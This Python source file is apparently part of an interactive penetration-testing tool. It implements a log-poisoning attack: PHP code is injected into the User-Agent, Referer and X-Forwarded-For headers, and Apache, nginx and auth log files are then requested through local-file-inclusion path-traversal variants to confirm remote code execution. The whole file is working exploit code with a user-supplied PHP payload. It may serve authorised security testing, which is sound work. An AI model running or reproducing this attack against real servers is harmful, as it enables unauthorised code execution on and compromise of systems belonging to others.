from __future__ import annotations

from . import scan_settings
from .banner import show_banner
from .colour_design_system import C, SEP, color, pause, _err, _hit, _info, _ok, _warn
from .http_engine import _get, _session
from .input_helpers import _ask
from .optional_deps import HAVE_REQ
from .payload_generators import _gen_traversal


def action_log_poison():
    show_banner()
    print(color("  ┌─ LOG POISONING", C.YELLOW + C.BOLD))
    print()
    _info("Step 1: Inject PHP code into server logs")
    _info("         via User-Agent / Referer header.")
    _info("Step 2: Read the log file via LFI.")
    _info("Step 3: Check if PHP code was executed.")
    print()

    if not HAVE_REQ:
        _err("pip install requests"); pause(); return

    url   = _ask("Target URL", "http://target.com/page.php?file=x")
    param = _ask("LFI Parameter", "file")

    # Inject PHP payload into logs
    php_payload = _ask(
        "PHP payload to inject",
        "<?php echo 'ODIVE_LP_'.phpversion(); ?>")

    print()
    _info("Injecting payload into User-Agent + Referer …")

    poison_session = _session(custom_ua=php_payload)
    poison_session.headers.update(
        {"Referer": php_payload,
         "X-Forwarded-For": php_payload})

    try:
        poison_session.get(url, timeout=scan_settings.TIMEOUT,
                           verify=scan_settings.VERIFY_TLS)
        _ok("Poison request sent.")
    except Exception as e:
        _err(f"Injection failed: {e}")
        pause(); return

    # Now try to read logs via LFI
    log_paths = [
        "/var/log/apache2/access.log",
        "/var/log/apache2/error.log",
        "/var/log/nginx/access.log",
        "/var/log/nginx/error.log",
        "/var/log/auth.log",
        "/proc/self/fd/1",
        "/proc/self/fd/2",
    ]
    print()
    _info("Testing LFI read on log files …")
    print()

    session   = _session()
    marker    = "ODIVE_LP_"
    confirmed = False

    for log_path in log_paths:
        payloads = _gen_traversal(
            log_path, 8, ["plain", "url", "double"])
        for pl, variant in payloads:
            resp = _get(session, url, param, pl)
            if resp and marker in resp.text:
                idx  = resp.text.find(marker)
                snip = resp.text[
                    max(0, idx - 10):idx + 80].strip()
                print(
                    f"  {color('[VULN]', C.RED + C.BOLD)}"
                    f"  {color(log_path, C.YELLOW)}")
                _hit("Variant", variant)
                _hit("Marker found",
                     color(marker, C.GREEN), C.GREEN)
                print()
                print(color("  ┌─ LOG CONTENT", C.DIM))
                print(f"    {color(snip, C.WHITE)}")
                confirmed = True
                break
            if confirmed:
                break
        if confirmed:
            break

    print(); print(SEP)
    if confirmed:
        _warn("Log Poisoning CONFIRMED.")
        _warn("The server is executing injected code.")
        _warn("This is a critical vulnerability (RCE).")
    else:
        _ok("Log poisoning not confirmed.")
        _info("Try different log paths or encodings.")
    print(SEP)
    pause()
